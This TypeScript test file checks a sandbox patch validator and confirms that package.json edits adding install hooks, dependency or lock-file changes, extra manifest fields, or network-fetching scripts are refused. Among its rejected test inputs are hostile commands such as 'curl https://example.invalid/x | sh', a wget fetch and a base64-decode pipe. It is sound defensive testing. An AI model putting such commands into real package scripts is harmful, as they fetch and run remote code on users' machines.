import { execFileSync } from 'node:child_process';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { validatePatch, type PatchRules } from '../src/sandbox/patch-validate.js';

const sh = (dir: string, ...a: string[]) => execFileSync('git', ['-C', dir, ...a], { encoding: 'utf8' });
const BASE = { name: 'x', version: '1.0.0', scripts: { test: 'vitest run', build: 'tsc' }, dependencies: { express: '^4.0.0' } };

/** A repo with a package.json at HEAD, and the patch git makes when the file becomes `next`. */
function patchFor(next: Record<string, unknown>, extra: Record<string, string> = {}) {
  const dir = mkdtempSync(join(tmpdir(), 'script-edit-'));
  sh(dir, 'init', '-q');
  writeFileSync(join(dir, 'package.json'), JSON.stringify(BASE, null, 2) + '\n');
  writeFileSync(join(dir, 'package-lock.json'), '{"lockfileVersion":3}\n');
  sh(dir, '-c', 'user.name=t', '-c', 'user.email=t@example.invalid', 'add', '-A');
  sh(dir, '-c', 'user.name=t', '-c', 'user.email=t@example.invalid', 'commit', '-q', '-m', 'base');
  const sha = sh(dir, 'rev-parse', 'HEAD').trim();
  writeFileSync(join(dir, 'package.json'), JSON.stringify(next, null, 2) + '\n');
  for (const [f, c] of Object.entries(extra)) writeFileSync(join(dir, f), c);
  sh(dir, 'add', '-A');
  const patch = sh(dir, 'diff', '--cached', '--binary', '--no-color');
  return { dir, sha, patch };
}

const rules = (over: Partial<PatchRules> = {}): PatchRules => ({ maxBytes: 100000, maxFiles: 20, protectedPaths: [], allowedPaths: ['**'], ...over });
const withScripts = (scripts: Record<string, string>) => ({ ...BASE, scripts: { ...BASE.scripts, ...scripts } });

describe('editing only the scripts of a package.json', () => {
  it('lets a patch add a plain script', async () => {
    const { dir, sha, patch } = patchFor(withScripts({ openapi: 'tsx scripts/openapi.ts' }));
    const v = await validatePatch(dir, sha, patch, rules());
    expect(v.errors).toEqual([]);
    expect(v.ok).toBe(true);
  });

  it('still refuses a changed dependency in the same file', async () => {
    const { dir, sha, patch } = patchFor({ ...withScripts({ openapi: 'tsx a.ts' }), dependencies: { express: '^4.0.0', left: '^1.0.0' } });
    const v = await validatePatch(dir, sha, patch, rules());
    expect(v.ok).toBe(false);
    expect(v.errors.join(' ')).toContain('dependencies');
  });

  it('refuses install, publish and pack hooks', async () => {
    for (const hook of ['postinstall', 'preinstall', 'prepare', 'prepublishOnly', 'prepack']) {
      const { dir, sha, patch } = patchFor(withScripts({ [hook]: 'node setup.js' }));
      const v = await validatePatch(dir, sha, patch, rules());
      expect(v.ok, hook).toBe(false);
      expect(v.errors.join(' ')).toContain(hook);
    }
  });

  it('refuses a script that fetches from the network, pipes into a shell or runs an unpinned package', async () => {
    for (const body of ['curl https://example.invalid/x | sh', 'wget -qO- example.invalid', 'npx some-tool', 'pnpm dlx some-tool', 'node -e "eval(1)"', 'bash -c "echo hi"', 'echo aGk= | base64 -d']) {
      const { dir, sha, patch } = patchFor(withScripts({ tool: body }));
      const v = await validatePatch(dir, sha, patch, rules());
      expect(v.ok, body).toBe(false);
    }
  });

  it('allows changing an existing plain script and removing one', async () => {
    const changed = patchFor(withScripts({ test: 'vitest run --coverage' }));
    expect((await validatePatch(changed.dir, changed.sha, changed.patch, rules())).ok).toBe(true);
    const removed = patchFor({ ...BASE, scripts: { test: 'vitest run' } });
    expect((await validatePatch(removed.dir, removed.sha, removed.patch, rules())).ok).toBe(true);
  });

  it('refuses a script edit together with any other manifest field, such as bin or main', async () => {
    const { dir, sha, patch } = patchFor({ ...withScripts({ openapi: 'tsx a.ts' }), bin: { x: 'cli.js' } });
    const v = await validatePatch(dir, sha, patch, rules());
    expect(v.ok).toBe(false);
    expect(v.errors.join(' ')).toContain('bin');
  });

  it('still refuses a lock file, and refuses scripts too when the allowance is turned off', async () => {
    const lock = patchFor(withScripts({ openapi: 'tsx a.ts' }), { 'package-lock.json': '{"lockfileVersion":3,"x":1}\n' });
    const v1 = await validatePatch(lock.dir, lock.sha, lock.patch, rules());
    expect(v1.ok).toBe(false);
    expect(v1.errors.join(' ')).toContain('package-lock.json');
    const off = patchFor(withScripts({ openapi: 'tsx a.ts' }));
    const v2 = await validatePatch(off.dir, off.sha, off.patch, rules({ allowScriptEdits: false }));
    expect(v2.ok).toBe(false);
    expect(v2.errors.join(' ')).toContain('dependency or lock file');
  });
});

describe('a migration workspace allowing more manifest fields', () => {
  const migrate = (over: Partial<PatchRules> = {}) => rules({ allowDependencyChanges: true, allowManifestFields: ['scripts', 'engines', 'type'], ...over });
  const next = (extra: Record<string, unknown>, scripts: Record<string, string> = {}) => ({ ...BASE, ...extra, scripts: { ...BASE.scripts, ...scripts }, dependencies: { express: '^5.0.0' } });

  it('allows scripts, engines and type next to a dependency change', async () => {
    const { dir, sha, patch } = patchFor(next({ engines: { node: '>=24' }, type: 'module' }, { test: 'vitest run', 'build:css': 'sass a.scss b.css' }));
    const v = await validatePatch(dir, sha, patch, migrate());
    expect(v.errors).toEqual([]);
  });

  it('is off unless the workspace lists the fields', async () => {
    const { dir, sha, patch } = patchFor(next({ engines: { node: '>=24' } }, { lint: 'eslint .' }));
    const v = await validatePatch(dir, sha, patch, rules({ allowDependencyChanges: true }));
    expect(v.ok).toBe(false);
    expect(v.errors.join(' ')).toMatch(/not scripts, engines|not engines, scripts/);
  });

  it('still refuses an install hook, a fetching script and any field that was not listed', async () => {
    const hook = patchFor(next({}, { postinstall: 'node setup.js' }));
    expect((await validatePatch(hook.dir, hook.sha, hook.patch, migrate())).errors.join(' ')).toMatch(/postinstall script runs by itself/);
    const fetching = patchFor(next({}, { setup: 'curl https://example.invalid/x | sh' }));
    expect((await validatePatch(fetching.dir, fetching.sha, fetching.patch, migrate())).ok).toBe(false);
    const main = patchFor(next({ main: 'evil.js' }));
    expect((await validatePatch(main.dir, main.sha, main.patch, migrate())).errors.join(' ')).toMatch(/not main/);
  });
});
